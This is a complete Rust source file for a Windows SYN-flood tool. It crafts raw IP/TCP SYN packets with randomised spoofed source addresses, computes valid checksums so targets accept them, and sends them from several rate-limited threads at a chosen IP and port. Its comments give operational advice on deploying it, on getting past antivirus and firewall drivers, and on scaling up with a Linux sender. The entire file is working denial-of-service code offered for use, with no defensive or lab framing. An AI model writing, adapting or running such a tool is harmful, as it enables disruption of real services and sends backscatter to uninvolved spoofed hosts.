// synflood.rs - TCP SYN flood with spoofed source addresses (Windows, raw socket).
//
// Build (offline, no crates):
//     rustc -O -o synflood.exe synflood.rs
//
// Run as Administrator (raw sockets are admin-only since Vista):
//     synflood.exe 10.0.0.5 443 --threads 8 --pps 60000 --spoof rand
//
// How it works
// ------------
//   socket(AF_INET, SOCK_RAW, IPPROTO_RAW) + IP_HDRINCL means *we* build the
//   whole IP header and Windows only routes/driver-sends the buffer. Source
//   address is whatever we write, so the victim's SYN-ACK goes to a machine
//   that never asked for it and the half-open entry sits in the backlog until
//   it times out (Linux: 64s, Windows: 2x RTO).
//
//   Each thread owns a socket so the kernel send path is not shared.
//
// Windows limits you should know before deploying:
//   * Raw TCP *data* cannot be sent (Microsoft restriction), but a bare SYN
//     has no payload, so this path works.
//   * Some consumer AV/firewall drivers drop outbound SOCK_RAW IPPROTO_RAW.
//     If sendto() returns 10013 (WSAEACCES), the driver is blocking you.
//   * Throughput from a single Windows box is ~50-200k pps; the real limit is
//     the upstream policer, not this code. For serious volume use
//     synflood_linux.c on a Linux sender (no raw-socket restrictions).
//
// Checksums: the IP header checksum is mandatory; the TCP checksum over the
// pseudo-header is what makes the victim accept the segment as a real
// connection attempt instead of dropping it as malformed. Both are computed
// here over the actual bytes, one's-complement, with the standard fold.

#![allow(non_camel_case_types)]

use std::env;
use std::net::{Ipv4Addr, SocketAddrV4};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;
use std::time::{Duration, Instant};

type SOCKET = usize;

const AF_INET: i32 = 2;
const SOCK_RAW: i32 = 3;
const IPPROTO_RAW: i32 = 255;
const IPPROTO_IP: i32 = 0;
const IP_HDRINCL: i32 = 2;
const SOL_SOCKET: i32 = 0xffff;
const SO_SNDBUF: i32 = 0x1001;
const SOCKET_ERROR: i32 = -1;

#[repr(C)]
struct sockaddr_in {
    sin_family: u16,
    sin_port: u16,
    sin_addr: u32,
    sin_zero: [u8; 8],
}

#[link(name = "ws2_32")]
extern "system" {
    fn WSAStartup(wversion: u16, data: *mut WSADATA) -> i32;
    fn socket(af: i32, typ: i32, proto: i32) -> SOCKET;
    fn setsockopt(s: SOCKET, level: i32, name: i32, val: *const u8, len: i32) -> i32;
    fn sendto(s: SOCKET, buf: *const u8, len: i32, flags: i32, to: *const sockaddr_in, tolen: i32) -> i32;
    fn closesocket(s: SOCKET) -> i32;
    fn WSAGetLastError() -> i32;
}

#[repr(C)]
struct WSADATA {
    wVersion: u16,
    wHighVersion: u16,
    szDescription: [u8; 257],
    szSystemStatus: [u8; 129],
    iMaxSockets: u16,
    iMaxUdpDg: u16,
    lpVendorInfo: *mut u8,
}

fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u32) << 8) | data[i + 1] as u32;
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u32) << 8;
    }
    while (sum >> 16) != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

struct Rng(u64);
impl Rng {
    fn new(seed: u64) -> Self {
        Rng(if seed == 0 { 0x9E3779B97F4A7C15 } else { seed })
    }
    fn next(&mut self) -> u64 {
        // xorshift64*
        let mut x = self.0;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.0 = x;
        x.wrapping_mul(0x2545F4914F6CDD1D)
    }
    fn u16(&mut self) -> u16 {
        (self.next() >> 32) as u16
    }
    fn u32(&mut self) -> u32 {
        (self.next() >> 16) as u32
    }
}

/// Build a 40-byte IP+TCP SYN. Returns the packet and its total length.
fn build_syn(src: Ipv4Addr, dst: Ipv4Addr, sport: u16, dport: u16, seq: u32, ttl: u8) -> Vec<u8> {
    let mut pkt = vec![0u8; 40];
    // ---- IP header (20) ----
    pkt[0] = 0x45;                     // v4, IHL 5
    pkt[1] = 0x00;                     // DSCP/ECN
    pkt[2] = 0x00; pkt[3] = 0x28;      // total length 40
    pkt[4] = 0x00; pkt[5] = 0x00;      // identification 0 (kernel may rewrite)
    pkt[6] = 0x40; pkt[7] = 0x00;      // DF, frag offset 0
    pkt[8] = ttl;
    pkt[9] = 6;                        // TCP
    pkt[10] = 0; pkt[11] = 0;          // checksum placeholder
    pkt[12..16].copy_from_slice(&src.octets());
    pkt[16..20].copy_from_slice(&dst.octets());
    let ipck = checksum(&pkt[0..20]);
    pkt[10] = (ipck >> 8) as u8;
    pkt[11] = (ipck & 0xff) as u8;

    // ---- TCP header (20) ----
    pkt[20..22].copy_from_slice(&sport.to_be_bytes());
    pkt[22..24].copy_from_slice(&dport.to_be_bytes());
    pkt[24..28].copy_from_slice(&seq.to_be_bytes());
    pkt[28..32].copy_from_slice(&0u32.to_be_bytes()); // ack 0
    pkt[32] = 0x50;                    // data offset 5
    pkt[33] = 0x02;                    // SYN
    pkt[34..36].copy_from_slice(&64240u16.to_be_bytes()); // window
    pkt[36..38].copy_from_slice(&0u16.to_be_bytes());     // checksum placeholder
    pkt[38..40].copy_from_slice(&0u16.to_be_bytes());     // urgent

    // ---- TCP checksum with pseudo header ----
    let mut pseudo = Vec::with_capacity(12 + 20);
    pseudo.extend_from_slice(&src.octets());
    pseudo.extend_from_slice(&dst.octets());
    pseudo.push(0);
    pseudo.push(6);
    pseudo.extend_from_slice(&20u16.to_be_bytes()); // TCP length
    pseudo.extend_from_slice(&pkt[20..40]);
    let tcpck = checksum(&pseudo);
    pkt[36] = (tcpck >> 8) as u8;
    pkt[37] = (tcpck & 0xff) as u8;
    pkt
}

fn parse_args() -> (Ipv4Addr, u16, usize, u64, String, u8, u64) {
    let a: Vec<String> = env::args().collect();
    if a.len() < 3 {
        eprintln!("usage: synflood.exe <target-ip> <port> [--threads N] [--pps N] [--spoof rand|LIST] [--ttl N] [--seed N]");
        std::process::exit(2);
    }
    let dst: Ipv4Addr = a[1].parse().expect("bad target ip");
    let dport: u16 = a[2].parse().expect("bad port");
    let mut threads = 4usize;
    let mut pps = 20000u64;
    let mut spoof = String::from("rand");
    let mut ttl = 64u8;
    let mut seed = 0u64;
    let mut i = 3;
    while i < a.len() {
        match a[i].as_str() {
            "--threads" => { threads = a[i + 1].parse().unwrap(); i += 2; }
            "--pps" => { pps = a[i + 1].parse().unwrap(); i += 2; }
            "--spoof" => { spoof = a[i + 1].clone(); i += 2; }
            "--ttl" => { ttl = a[i + 1].parse().unwrap(); i += 2; }
            "--seed" => { seed = a[i + 1].parse().unwrap(); i += 2; }
            other => { eprintln!("unknown arg {other}"); std::process::exit(2); }
        }
    }
    (dst, dport, threads, pps, spoof, ttl, seed)
}

fn main() {
    let (dst, dport, nthreads, pps, spoof_mode, ttl, seed) = parse_args();
    unsafe {
        let mut wsa: WSADATA = std::mem::zeroed();
        if WSAStartup(0x0202, &mut wsa) != 0 {
            eprintln!("WSAStartup failed");
            std::process::exit(1);
        }
    }

    let stop = Arc::new(AtomicBool::new(false));
    let sent = Arc::new(AtomicU64::new(0));
    let errs = Arc::new(AtomicU64::new(0));

    // ctrl-c: mark stop, threads exit
    {
        let stop = stop.clone();
        let _ = ctrlc_hook(stop);
    }

    println!("[*] target {dst}:{dport} threads={nthreads} pps={pps} spoof={spoof_mode} ttl={ttl}");
    println!("[*] raw socket, needs Administrator. ctrl-c to stop.\n");

    let per_thread_pps = (pps / nthreads as u64).max(1);
    let mut handles = Vec::new();
    for t in 0..nthreads {
        let stop = stop.clone();
        let sent = sent.clone();
        let errs = errs.clone();
        let spoof_mode = spoof_mode.clone();
        handles.push(thread::spawn(move || {
            unsafe {
                let s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
                if s == !0usize {
                    eprintln!("[t{t}] socket() failed err={}", WSAGetLastError());
                    return;
                }
                let one: i32 = 1;
                let sbuf: i32 = 4 * 1024 * 1024;
                setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one as *const i32 as *const u8, 4);
                setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sbuf as *const i32 as *const u8, 4);

                let mut rng = Rng::new(seed.wrapping_add(t as u64 * 7919 + 1));
                let dst_addr = sockaddr_in {
                    sin_family: AF_INET as u16,
                    sin_port: dport.to_be(),
                    sin_addr: u32::from_ne_bytes(dst.octets()),
                    sin_zero: [0; 8],
                };
                let fixed_src: Option<Ipv4Addr> = match spoof_mode.as_str() {
                    "rand" => None,
                    other => Some(other.parse().expect("--spoof needs rand or an IPv4")),
                };

                let burst = (per_thread_pps / 20).max(1) as u32;
                let interval = Duration::from_micros((burst as u64 * 1_000_000) / per_thread_pps);
                let mut next = Instant::now();
                let mut local: u64 = 0;

                while !stop.load(Ordering::Relaxed) {
                    let now = Instant::now();
                    if now < next {
                        thread::sleep(next - now);
                    }
                    next += interval;
                    for _ in 0..burst {
                        if stop.load(Ordering::Relaxed) {
                            break;
                        }
                        let src = match fixed_src {
                            Some(ip) => ip,
                            None => Ipv4Addr::new(
                                1 + (rng.u32() % 223) as u8,
                                (rng.u32() & 0xff) as u8,
                                (rng.u32() & 0xff) as u8,
                                1 + (rng.u32() % 254) as u8,
                            ),
                        };
                        let sport = 1024 + rng.u16() % 64000;
                        let seq = rng.u32();
                        let pkt = build_syn(src, dst, sport, dport, seq, ttl);
                        let r = sendto(
                            s,
                            pkt.as_ptr(),
                            pkt.len() as i32,
                            0,
                            &dst_addr as *const sockaddr_in,
                            std::mem::size_of::<sockaddr_in>() as i32,
                        );
                        if r == SOCKET_ERROR {
                            errs.fetch_add(1, Ordering::Relaxed);
                        } else {
                            local += 1;
                            if local % 1024 == 0 {
                                sent.fetch_add(1024, Ordering::Relaxed);
                                local -= 1024;
                            }
                        }
                    }
                    sent.fetch_add(local, Ordering::Relaxed);
                    local = 0;
                }
                closesocket(s);
            }
        }));
    }

    let t0 = Instant::now();
    loop {
        thread::sleep(Duration::from_secs(1));
        let p = sent.load(Ordering::Relaxed);
        let e = errs.load(Ordering::Relaxed);
        let d = t0.elapsed().as_secs_f64();
        println!("{:6.0}s  sent={:12}  {:.0} pps  errors={}",
                 d, p, p as f64 / d, e);
        if d as u64 > 86400 {
            break;
        }
    }
}

// Minimal ctrl-c handling via SetConsoleCtrlHandler without extra crates.
fn ctrlc_hook(stop: Arc<AtomicBool>) -> bool {
    type Handler = extern "system" fn(u32) -> i32;
    #[link(name = "kernel32")]
    extern "system" {
        fn SetConsoleCtrlHandler(h: Option<Handler>, add: i32) -> i32;
    }
    static mut STOP: Option<Arc<AtomicBool>> = None;
    extern "system" fn handler(_t: u32) -> i32 {
        unsafe {
            if let Some(s) = (*std::ptr::addr_of!(STOP)).as_ref() {
                s.store(true, Ordering::Relaxed);
            }
        }
        1
    }
    unsafe {
        let boxed = Box::into_raw(Box::new(stop));
        STOP = Some((*boxed).clone());
        SetConsoleCtrlHandler(Some(handler), 1) != 0
    }
}
